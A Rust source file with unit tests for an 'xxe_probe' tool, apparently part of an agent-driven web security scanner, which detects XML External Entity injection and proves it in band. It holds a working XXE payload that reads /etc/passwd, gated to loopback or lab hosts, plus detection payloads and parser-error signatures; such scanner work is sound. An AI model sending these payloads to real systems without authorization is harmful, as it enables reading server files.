//! `xxe_probe` — test an XML-accepting endpoint for XML External Entity (XXE)
//! injection, IN-BAND only.
//!
//! Two parts, mirroring `cors_probe` / `host_header_probe`:
//!   1. Offline (always): decide whether the captured request actually accepts
//!      XML (an XML / SOAP `Content-Type`, or a body that starts with an XML
//!      declaration or a SOAP envelope). Sends nothing.
//!   2. Active (one or two sends, gated by the capture-not-send fence exactly
//!      like `cors_probe`): send ONE benign detection payload that defines an
//!      external entity pointing at a nonexistent local resource and references
//!      it. If the response names the file or errors with a libxml2-style "failed
//!      to load external entity", the parser seems to load external entities (a high
//!      candidate). Only on a loopback / lab target, send a second payload
//!      that reads `/etc/passwd`; if its signature comes back, that is a proven
//!      in-band file read (critical). No out-of-band / collaborator path: the
//!      collaborator is not built, so every proof is in-band.
//!
//! XXE methodology adapted from Claude-BugHunter (CC-BY-4.0),
//! github.com/elementalsouls/Claude-BugHunter — our own Rust, their checklist:
//! external-entity file read, the in-band reflection channel, and treating a
//! DOCTYPE-disallowed parser error as the hardened (not-vulnerable) case.

use std::sync::PoisonError;
use std::time::Duration;

use rever_scope::fence::{is_lab_host, is_loopback_host};
use rever_tools_api::tool::{BoxFuture, Tool, ToolContext, ToolDef};
use rever_tools_api::utils::{ToolResult, err, ok};
use rever_tools_http::{RequestSpec, build_spec_ignoring_body, send};
use serde_json::{Value, json};

use crate::args::{text, validate};
use crate::common::random_nonce;
use crate::{pretty, schema};

const SEND_TIMEOUT: Duration = Duration::from_secs(15);

/// `/etc/passwd`'s first line signature. A harmless, canonical marker for an
/// in-band file read on an owned loopback / lab box.
const PASSWD_SIGS: [&str; 2] = ["root:x:0:0:", "root:*:0:0:"];

/// Error fragments of a parser that TRIED to load an external entity: libxml2 and
/// friends print one of these when the SYSTEM target cannot be fetched. They print it
/// too when the document itself does not load, so this is a sign and no proof.
const ATTEMPTED_SIGS: [&str; 3] = [
    "failed to load external entity",
    "failed to load entity",
    "error parsing external entity",
];

/// Error fragments of a HARDENED parser: it rejected the DOCTYPE / DTD outright,
/// so no external entity is ever resolved. Checked first, so a "disallowed"
/// message is never mistaken for an attempted load.
const HARDENED_SIGS: [&str; 8] = [
    "doctype is disallowed",
    "doctype is not allowed",
    "doctypes are not allowed",
    "doctype is forbidden",
    "dtd is prohibited",
    "dtds are not allowed",
    "external entities are not allowed",
    "access is not allowed due to restriction",
];

/// Whether the captured endpoint accepts XML. `content_type` is the request's
/// `Content-Type`; `body` is the request body. Narrow by design: the scan wires
/// `xxe_probe` only where this returns `true`, so JSON / form / plain endpoints
/// stay clear and the invariant tests hold.
pub fn is_xml_endpoint(content_type: Option<&str>, body: Option<&str>) -> bool {
    if let Some(ct) = content_type {
        let ct = ct.to_ascii_lowercase();
        if ct.contains("application/xml")
            || ct.contains("text/xml")
            || ct.contains("application/soap+xml")
            || ct.contains("+xml")
        {
            return true;
        }
    }
    body.is_some_and(body_is_xml)
}

/// Whether a request body is XML / SOAP by its own content: an XML declaration,
/// a DOCTYPE, or a SOAP envelope element at the start (leading whitespace and a
/// BOM skipped).
fn body_is_xml(body: &str) -> bool {
    let trimmed = body.trim_start_matches(['\u{feff}', ' ', '\t', '\r', '\n']);
    let lower = trimmed.to_ascii_lowercase();
    lower.starts_with("<?xml")
        || lower.starts_with("<!doctype")
        || lower.starts_with("<soap:envelope")
        || lower.starts_with("<soapenv:envelope")
        || lower.starts_with("<env:envelope")
        || lower.starts_with("<envelope")
}

/// A benign detection payload: an external entity pointing at a NONEXISTENT
/// local file whose name carries `marker`, referenced in the body. A vulnerable
/// parser tries to load it and prints an error with the file's name or "failed to
/// load external entity"; nothing real is read.
fn detection_payload(marker: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
         <!DOCTYPE probe [\n  <!ENTITY {marker} SYSTEM \"file:///nonexistent-{marker}.txt\">\n]>\n\
         <probe>&{marker};</probe>"
    )
}

/// The loopback / lab-only escalation: read `/etc/passwd` through an external
/// entity. If its signature comes back in the response, that is a proven in-band
/// file read.
fn file_read_payload(marker: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
         <!DOCTYPE probe [\n  <!ENTITY {marker} SYSTEM \"file:///etc/passwd\">\n]>\n\
         <probe>&{marker};</probe>"
    )
}

/// One XXE weakness found for the endpoint. `id` is the finding tag.
#[derive(Clone, Debug, PartialEq, Eq)]
struct Issue {
    id: &'static str,
    severity: &'static str,
    /// `true` while the parser only shows signs of loading external entities;
    /// `false` once data (a file read) was reflected back.
    candidate: bool,
    title: String,
    detail: String,
}

fn severity_rank(severity: &str) -> u8 {
    match severity {
        "critical" => 5,
        "high" => 4,
        "medium" => 3,
        "low" => 2,
        _ => 1,
    }
}

/// Decide what one response proves. `marker` is the unique token the payload
/// embedded; `file_read` is `true` for the `/etc/passwd` escalation response.
/// Hardened parser errors win first (not vulnerable), then a file-read signature
/// (critical), then a sign that the parser tried to load the entity (high candidate).
fn classify(body: &str, marker: &str, file_read: bool) -> Option<Issue> {
    let lower = body.to_ascii_lowercase();
    if HARDENED_SIGS.iter().any(|sig| lower.contains(sig)) {
        return None;
    }
    if file_read && PASSWD_SIGS.iter().any(|sig| body.contains(sig)) {
        return Some(Issue {
            id: "xxe_file_read",
            severity: "critical",
            candidate: false,
            title: "XXE: a local file was read and reflected in the response".to_owned(),
            detail: "An external entity pointing at /etc/passwd was sent and its contents came back in the response body. External entities are resolved and the data they read returns in band: a complete XXE file read. Disable DOCTYPE and external entity resolution in the XML parser (with libxml2: leave XML_PARSE_NOENT and XML_PARSE_DTDLOAD off).".to_owned(),
        });
    }
    if names_the_file(body, marker) || ATTEMPTED_SIGS.iter().any(|sig| lower.contains(sig)) {
        return Some(Issue {
            id: "xxe_external_entity",
            severity: "high",
            candidate: true,
            title: "The XML parser seems to load external entities (in-band XXE)".to_owned(),
            detail: "An external entity pointing at a nonexistent local file was sent and the response named that file or returned an external entity load failure error. That is a sign that external entities are enabled which can lead to a local file read or SSRF. On an owned loopback or lab target the file read payload proves it. Disable DOCTYPE and external entity resolution in the parser.".to_owned(),
        });
    }
    None
}

/// Whether an error is about the file of the payload. A page that shows the XML it was
/// sent has the name too, in any encoding right behind `SYSTEM`, and a parser that turns
/// entities away names it as the `system_id`. "undefined entity" names the entity alone.
fn names_the_file(body: &str, marker: &str) -> bool {
    body.match_indices(&format!("nonexistent-{marker}"))
        .any(|(at, _)| {
            let before: String = body[..at].chars().rev().take(30).collect();
            !before.to_ascii_lowercase().contains("metsys")
        })
}

/// Keep the single strongest issue (one endpoint per call, so dedup by endpoint
/// collapses to at most one finding): higher severity wins, then a proven file
/// read beats a support candidate.
fn strongest(issues: Vec<Issue>) -> Option<Issue> {
    issues
        .into_iter()
        .max_by_key(|issue| (severity_rank(issue.severity), u8::from(!issue.candidate)))
}

/// Set one request header, replacing any existing value case-insensitively.
fn set_header(spec: &mut RequestSpec, name: &str, value: &str) {
    spec.headers
        .retain(|key, _| !key.eq_ignore_ascii_case(name));
    spec.headers.insert(name.to_owned(), value.to_owned());
}

/// Build an XML send variant off `base`: replace the body with `payload`, force
/// an XML content type, and drop a stale `Content-Length` (the transport sets
/// the right one from the new body).
fn xml_variant(base: &RequestSpec, payload: String) -> RequestSpec {
    let mut variant = base.clone();
    variant
        .headers
        .retain(|key, _| !key.eq_ignore_ascii_case("content-length"));
    set_header(&mut variant, "Content-Type", "application/xml");
    variant.body = Some(payload);
    // An XML body is a write; some servers only accept it on POST.
    if variant.method.eq_ignore_ascii_case("GET") || variant.method.eq_ignore_ascii_case("HEAD") {
        variant.method = "POST".to_owned();
    }
    variant
}

/// What one active send found, for the report.
struct SendView {
    stage: &'static str,
    attempted: bool,
    sent: bool,
    status: u16,
    note: String,
    issue: Option<Issue>,
}

/// Build `{vulnerable, endpoint, offline, active, findings, findingsCount}` from
/// the offline XML decision and the active sends.
fn report(is_xml: bool, content_type: Option<&str>, active: Vec<SendView>) -> Value {
    let issues: Vec<Issue> = active
        .iter()
        .filter_map(|view| view.issue.clone())
        .collect();
    let best = strongest(issues);
    let findings: Vec<Value> = best
        .iter()
        .map(|issue| {
            json!({
                "tag": issue.id,
                "severity": issue.severity,
                "category": "vuln",
                "status": if issue.candidate { "candidate" } else { "validated" },
                "title": issue.title,
                "detail": issue.detail,
            })
        })
        .collect();

    json!({
        // Top-level boolean so the scan's `probe_fired` records this machine
        // probe as fired when it proved something; a candidate leaves it false.
        "vulnerable": best.as_ref().is_some_and(|issue| !issue.candidate),
        "endpoint": {
            "xmlAccepting": is_xml,
            "contentType": content_type,
        },
        "active": active
            .iter()
            .map(|view| json!({
                "stage": view.stage,
                "attempted": view.attempted,
                "sent": view.sent,
                "status": view.status,
                "note": view.note,
            }))
            .collect::<Vec<_>>(),
        "findings": findings,
        "findingsCount": findings.len(),
        "note": if !is_xml {
            "The endpoint does not accept XML so it is not an XXE target. Nothing was sent.".to_owned()
        } else if findings.is_empty() {
            "No XXE sign was found. The parser rejected the DOCTYPE or the external entity or the response has no channel that reflects it.".to_owned()
        } else {
            "A candidate means the parser seems to load external entities and leaves `vulnerable` false; validated means an actual file read came back in band. Out-of-band exfiltration is not attempted (no collaborator is set up).".to_owned()
        },
    })
}

pub struct XxeProbe;

impl Tool for XxeProbe {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "xxe_probe",
            "Test an XML-accepting endpoint for XML External Entity (XXE) injection, IN-BAND only (no out-of-band / collaborator path; the collaborator is not built). OFFLINE it confirms the captured request accepts XML (an application/xml, text/xml, application/soap+xml or +xml Content-Type, or a body starting with an XML declaration, a DOCTYPE or a SOAP envelope). It then sends ONE benign detection payload: an external entity pointing at a nonexistent local file, referenced in the body. If the response names that file or errors with a libxml2-style 'failed to load external entity', the parser seems to load external entities (high candidate). Only on a loopback / lab target it sends a second payload that reads /etc/passwd; if the signature comes back, that is a proven in-band file read (critical). Both sends go through the capture-not-send fence like every active probe, so off a loopback / lab target a state-changing request is recorded, not sent. Dedupes by (endpoint) and returns a top-level `vulnerable` boolean, true only for the proven file read. XXE methodology adapted from Claude-BugHunter (CC-BY-4.0).",
            schema(
                json!({
                    "requestId": { "type": "string", "description": "A captured request to an XML / SOAP endpoint (an XML Content-Type, or an XML / SOAP body)" },
                    "active": { "type": "boolean", "description": "Send the detection payload, plus the file-read escalation on a loopback / lab target (default true); false analyzes the capture only" }
                }),
                &["requestId"],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let request_id = text(&args, "requestId").unwrap_or_default().to_owned();
            let want_active = args.get("active").and_then(Value::as_bool).unwrap_or(true);

            // One lock: read the base spec. Drop it before any send so the store
            // is not held across awaits.
            let (base, whole_body) = {
                let store = ctx.traffic.lock().unwrap_or_else(PoisonError::into_inner);
                let stored = store.get(&request_id);
                let whole_body = stored.map_or(Ok(()), |stored| stored.check_body_is_whole());
                match build_spec_ignoring_body(&store, &request_id) {
                    Ok(spec) => (spec, whole_body),
                    Err(error) => return err(error),
                }
            };

            let content_type = base
                .headers
                .iter()
                .find(|(key, _)| key.eq_ignore_ascii_case("content-type"))
                .map(|(_, value)| value.clone());
            let is_xml = is_xml_endpoint(content_type.as_deref(), base.body.as_deref());
            // The start of a body tells whether it is XML. With none of it left, "accepts no
            // XML" would be a guess.
            if !is_xml
                && base.body.is_none()
                && let Err(error) = whole_body
            {
                return err(error);
            }

            let mut active: Vec<SendView> = Vec::new();
            if want_active && is_xml {
                // Detection payload: benign, gated by the fence like cors_probe.
                let marker = random_nonce();
                let variant = xml_variant(&base, detection_payload(&marker));
                let out = send(&variant, SEND_TIMEOUT).await;
                let sent = out.status != 0 && out.status != 204 && out.error.is_none();
                let issue = if sent {
                    classify(&out.body, &marker, false)
                } else {
                    None
                };
                active.push(SendView {
                    stage: "detect",
                    attempted: true,
                    sent,
                    status: out.status,
                    note: out.error.unwrap_or_else(|| {
                        if sent {
                            "sent the external entity detection payload once".to_owned()
                        } else {
                            "not sent (the fence blocked a state-changing request or the send failed): offline analysis only".to_owned()
                        }
                    }),
                    issue,
                });

                // File-read escalation: only on an owned loopback / lab target.
                if is_loopback_host(&base.url) || is_lab_host(&base.url) {
                    let marker = random_nonce();
                    let variant = xml_variant(&base, file_read_payload(&marker));
                    let out = send(&variant, SEND_TIMEOUT).await;
                    let sent = out.status != 0 && out.status != 204 && out.error.is_none();
                    let issue = if sent {
                        classify(&out.body, &marker, true)
                    } else {
                        None
                    };
                    active.push(SendView {
                        stage: "file_read",
                        attempted: true,
                        sent,
                        status: out.status,
                        note: out.error.unwrap_or_else(|| {
                            if sent {
                                "sent the /etc/passwd read payload once on a loopback / lab host"
                                    .to_owned()
                            } else {
                                "not sent (the send failed).".to_owned()
                            }
                        }),
                        issue,
                    });
                }
            } else if !is_xml {
                active.push(SendView {
                    stage: "offline",
                    attempted: false,
                    sent: false,
                    status: 0,
                    note: "The endpoint does not accept XML, so nothing was sent.".to_owned(),
                    issue: None,
                });
            } else {
                active.push(SendView {
                    stage: "offline",
                    attempted: false,
                    sent: false,
                    status: 0,
                    note: "active=false so nothing was sent: offline analysis only.".to_owned(),
                    issue: None,
                });
            }

            ok(pretty(&report(is_xml, content_type.as_deref(), active)))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn is_xml_endpoint_matches_xml_and_soap_content_types() {
        assert!(is_xml_endpoint(Some("application/xml"), None));
        assert!(is_xml_endpoint(Some("text/xml; charset=utf-8"), None));
        assert!(is_xml_endpoint(Some("application/soap+xml"), None));
        assert!(is_xml_endpoint(Some("application/atom+xml"), None));
        assert!(is_xml_endpoint(Some("APPLICATION/XML"), None));
    }

    #[test]
    fn is_xml_endpoint_rejects_json_and_form_content_types() {
        assert!(!is_xml_endpoint(Some("application/json"), None));
        assert!(!is_xml_endpoint(
            Some("application/x-www-form-urlencoded"),
            None
        ));
        assert!(!is_xml_endpoint(Some("text/plain"), None));
        assert!(!is_xml_endpoint(None, None));
    }

    #[test]
    fn is_xml_endpoint_matches_xml_and_soap_bodies_without_a_content_type() {
        assert!(is_xml_endpoint(None, Some("<?xml version=\"1.0\"?><a/>")));
        assert!(is_xml_endpoint(
            None,
            Some("  \n<soap:Envelope xmlns:soap=\"...\"></soap:Envelope>")
        ));
        assert!(is_xml_endpoint(None, Some("<soapenv:Envelope/>")));
        assert!(is_xml_endpoint(None, Some("<!DOCTYPE foo>")));
        // A JSON body is not XML.
        assert!(!is_xml_endpoint(None, Some("{\"a\":1}")));
        assert!(!is_xml_endpoint(None, Some("a=1&b=2")));
    }

    #[test]
    fn detection_payload_defines_and_references_the_marker_entity() {
        let payload = detection_payload("zabcdz");
        assert!(payload.contains("<!ENTITY zabcdz SYSTEM"));
        assert!(payload.contains("file:///nonexistent-zabcdz.txt"));
        assert!(payload.contains("&zabcdz;"));
        // Benign: it never names a real file.
        assert!(!payload.contains("/etc/passwd"));
    }

    #[test]
    fn file_read_payload_targets_etc_passwd_through_the_entity() {
        let payload = file_read_payload("zabcdz");
        assert!(payload.contains("<!ENTITY zabcdz SYSTEM \"file:///etc/passwd\">"));
        assert!(payload.contains("&zabcdz;"));
    }

    #[test]
    fn classify_an_error_with_the_file_name_is_high_candidate() {
        let body = "I/O error: cannot open file:///nonexistent-zabcdz.txt";
        let issue = classify(body, "zabcdz", false).expect("file named");
        assert_eq!(issue.id, "xxe_external_entity");
        assert_eq!(issue.severity, "high");
        assert!(
            issue.candidate,
            "a sign of entity support, not yet a data read"
        );
    }

    /// A page that shows the XML it was sent, and a parser that knows no such entity
    /// because it never loaded the declaration.
    #[test]
    fn classify_an_echo_or_an_unknown_entity_is_nothing() {
        let echo = format!("<pre>{}</pre>", detection_payload("zabcdz"));
        let escaped = echo.replace('<', "&lt;").replace('>', "&gt;");
        let encoded = crate::common::encode_uri_component(&echo);
        let unknown = "undefined entity &zabcdz;: line 5, column 7".to_owned();
        let forbidden = "EntitiesForbidden(name='zabcdz', system_id='file:///nonexistent-zabcdz.txt', public_id=None)".to_owned();
        let restricted = "Failed to read external document 'nonexistent-zabcdz.txt', because 'file' access is not allowed due to restriction set by the accessExternalDTD property.".to_owned();
        for body in [&echo, &escaped, &encoded, &unknown, &forbidden, &restricted] {
            assert_eq!(classify(body, "zabcdz", false), None, "{body}");
        }
        // The error next to the echo is one.
        let debug = format!("{echo} FileNotFoundException: /nonexistent-zabcdz.txt (No such file)");
        assert!(classify(&debug, "zabcdz", false).is_some());
    }

    #[test]
    fn classify_failed_to_load_external_entity_error_is_high_candidate() {
        // libxml2's exact message when it tries and fails to fetch the entity.
        let body = "warning: failed to load external entity \"file:///x\"";
        let issue = classify(body, "zmissingz", false).expect("attempted load proven");
        assert_eq!(issue.id, "xxe_external_entity");
        assert_eq!(issue.severity, "high");
        assert!(issue.candidate);
    }

    #[test]
    fn classify_passwd_signature_on_file_read_payload_is_critical() {
        let body = "<probe>root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:</probe>";
        let issue = classify(body, "zabcdz", true).expect("file read reflected");
        assert_eq!(issue.id, "xxe_file_read");
        assert_eq!(issue.severity, "critical");
        assert!(!issue.candidate, "a reflected file read is validated");
    }

    #[test]
    fn classify_passwd_signature_only_counts_on_the_file_read_payload() {
        // The same content on the detection payload is not a file-read proof; it
        // still has the entity marker absent and no attempted-load error here.
        let body = "root:x:0:0:root:/root:/bin/bash";
        assert_eq!(classify(body, "zabcdz", false), None);
    }

    #[test]
    fn classify_hardened_doctype_disallowed_is_not_vulnerable() {
        // Even if an attempted-load fragment were present, a hardened parser that
        // rejects the DOCTYPE wins: no external entity was ever resolved.
        let body = "org.xml.sax.SAXParseException: DOCTYPE is disallowed when the feature is set";
        assert_eq!(classify(body, "zabcdz", false), None);
    }

    #[test]
    fn classify_plain_ok_response_is_not_vulnerable() {
        assert_eq!(classify("<ok>received</ok>", "zabcdz", false), None);
    }

    #[test]
    fn strongest_keeps_critical_file_read_over_high_candidate() {
        let candidate = classify("failed to load external entity", "zmissingz", false).unwrap();
        let validated = classify("root:x:0:0:root:/root:/bin/bash", "zabcdz", true).unwrap();
        let best = strongest(vec![candidate, validated.clone()]).unwrap();
        assert_eq!(best, validated);
    }

    #[test]
    fn report_sets_vulnerable_true_and_counts_one_finding() {
        let active = vec![SendView {
            stage: "file_read",
            attempted: true,
            sent: true,
            status: 200,
            note: String::new(),
            issue: classify("root:x:0:0:root:/root:/bin/bash", "zabcdz", true),
        }];
        let out = report(true, Some("application/xml"), active);
        assert_eq!(out["vulnerable"], json!(true));
        assert_eq!(out["findingsCount"], json!(1));
        assert_eq!(out["findings"][0]["severity"], "critical");
        assert_eq!(out["findings"][0]["status"], "validated");
    }

    #[test]
    fn a_sign_without_a_file_read_is_a_candidate_and_no_hit() {
        let active = vec![SendView {
            stage: "detect",
            attempted: true,
            sent: true,
            status: 500,
            note: String::new(),
            issue: classify("failed to load external entity", "zabcdz", false),
        }];
        let out = report(true, Some("application/xml"), active);
        assert_eq!(out["vulnerable"], json!(false));
        assert_eq!(out["findings"][0]["status"], "candidate");
    }

    #[test]
    fn report_marks_not_vulnerable_when_nothing_proved() {
        let active = vec![SendView {
            stage: "detect",
            attempted: true,
            sent: true,
            status: 200,
            note: String::new(),
            issue: None,
        }];
        let out = report(true, Some("text/xml"), active);
        assert_eq!(out["vulnerable"], json!(false));
        assert_eq!(out["findingsCount"], json!(0));
    }

    #[test]
    fn report_marks_not_xml_endpoint_as_not_vulnerable() {
        let active = vec![SendView {
            stage: "offline",
            attempted: false,
            sent: false,
            status: 0,
            note: String::new(),
            issue: None,
        }];
        let out = report(false, Some("application/json"), active);
        assert_eq!(out["vulnerable"], json!(false));
        assert_eq!(out["endpoint"]["xmlAccepting"], json!(false));
    }
}
